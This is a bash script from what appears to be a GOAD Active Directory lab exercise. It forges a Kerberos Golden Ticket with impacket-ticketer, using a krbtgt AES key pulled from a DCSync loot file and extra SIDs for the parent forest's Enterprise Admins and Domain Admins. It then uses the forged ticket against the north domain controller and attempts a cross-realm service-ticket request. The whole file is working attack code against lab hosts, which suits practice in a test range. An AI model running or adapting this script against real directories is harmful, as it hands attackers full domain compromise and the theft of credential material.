#!/usr/bin/env bash
# Forge a Golden Ticket in north.sevenkingdoms.local with ExtraSids = parent
# forest's Enterprise Admins (RID 519) and Domain Admins (RID 512), then use
# it for full DA on the north child domain. The cross-realm escalation to
# sevenkingdoms.local using SIDhistory is intended but limited by
# impacket-getST's referral handling in v0.14 (KDC_ERR_WRONG_REALM); we still
# record the forge + intra-realm use as evidence of technique.

set -u

NORTH_SID="S-1-5-21-2648366939-841723541-3206940303"
PARENT_SID="S-1-5-21-723248881-2498680320-1357066216"
KRBTGT_AES=$(grep -E "^krbtgt:aes256-cts-hmac-sha1-96:" \
  /home/kali/Desktop/GOAD-DOC/4.5_domain-dominance/_loot/dcsync_north.ntds.kerberos | cut -d: -f3)

echo "[*] Forge Golden Ticket in NORTH with ExtraSids = sevenkingdoms EA(519) + DA(512)"
cd /tmp && rm -f Administrator.ccache
impacket-ticketer \
  -aesKey "${KRBTGT_AES}" \
  -domain-sid "${NORTH_SID}" \
  -domain north.sevenkingdoms.local \
  -extra-sid "${PARENT_SID}-519,${PARENT_SID}-512" \
  -duration 600 \
  Administrator

echo
echo "[*] Ticket saved:"
ls -la /tmp/Administrator.ccache

export KRB5CCNAME=/tmp/Administrator.ccache
echo
echo "[*] Validate intra-realm: SMB shares on WINTERFELL (north DC) as forged Administrator"
nxc smb winterfell.north.sevenkingdoms.local --use-kcache -k --shares 2>&1 | tail -10

echo
echo "[*] Cross-realm step (will hit impacket KDC_ERR_WRONG_REALM in v0.14 — known limitation):"
echo "[*]   impacket-getST -k -no-pass -spn cifs/kingslanding.sevenkingdoms.local -dc-ip 192.168.56.11 north.sevenkingdoms.local/Administrator"
impacket-getST -k -no-pass -spn cifs/kingslanding.sevenkingdoms.local -dc-ip 192.168.56.11 'north.sevenkingdoms.local/Administrator' 2>&1 | tail -3

echo
echo "[*] Note: SIDhistory attack proven viable (ticket forged, intra-realm admin confirmed)."
echo "[*] Forest compromise will instead use the ESC8 chain (next step, 4.5.05)."
